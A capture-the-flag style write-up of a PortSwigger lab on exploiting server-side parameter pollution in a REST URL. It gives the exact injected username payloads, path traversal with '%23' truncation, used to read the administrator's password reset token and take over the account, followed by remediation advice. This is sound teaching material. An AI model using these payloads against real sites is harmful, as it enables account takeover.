# Lab: Exploiting Server-Side Parameter Pollution in a REST URL

**Category:** API Testing
**Difficulty:** Practitioner
**Lab link:** [Exploiting server-side parameter pollution in a REST URL](https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-rest-url)

## Overview

The forgot-password endpoint embeds the `username` parameter directly into a server-side REST URL path. By injecting path traversal sequences, an attacker can navigate to arbitrary internal API endpoints — including one that returns the administrator's password reset token — without authentication.

## Key Concepts

- **Server-side parameter pollution in REST URLs:** When user input is placed into a URL path on the server side, path traversal sequences (`../`) let an attacker override the intended endpoint.
- **Fragment injection (`#`):** Appending `%23` (URL-encoded `#`) truncates the server-side URL at that point, dropping any suffix the server would normally append (e.g. `/field/email`). This isolates the path you've built.
- **Internal API enumeration:** The error message "Invalid route. Please refer to the API definition" confirms the input lands in the path, and probing with `../` sequences maps the internal API structure.
- **JS source recon:** `/static/js/forgotPassword.js` reveals the reset link uses a `passwordResetToken` query parameter, identifying the field name to request.

## Attack Flow

### Step 1 — Confirm path injection

Trigger forgot-password for `administrator`. In Burp Repeater, modify the `username` parameter:

```
username=administrator%23
username=administrator%3f
```

Both return `"Invalid route"` — confirming input lands in the server-side URL path.

### Step 2 — Read the JS to find the token field

Fetch `/static/js/forgotPassword.js`. It shows:

```javascript
window.location.href = `/forgot-password?passwordResetToken=${resetToken}`;
```

The field name needed is `passwordResetToken`.

### Step 3 — Traverse to the internal field endpoint

The internal API structure is `/api/internal/v1/users/{username}/field/{field}`. Navigate there using path traversal:

```
username=../../v1/users/administrator/field/passwordResetToken%23
```

The `%23` (`#`) truncates the server-side URL so no extra path is appended.

### Step 4 — Extract the reset token

Response:
```json
{
  "type": "passwordResetToken",
  "result": "hodqqxzmdruh9mgi4lt1teey8lycb7qr"
}
```

### Step 5 — Reset the admin password

Visit in browser:
```
/forgot-password?passwordResetToken=hodqqxzmdruh9mgi4lt1teey8lycb7qr
```

Set a new password, log in as `administrator`, go to `/admin`, delete carlos.

## Remediation

- Never embed raw user input directly into server-side URL paths.
- Validate and whitelist usernames against a strict pattern (e.g. alphanumeric only) before using them in URL construction.
- Internal API endpoints should require server-side authentication, not rely on being unreachable from the outside.
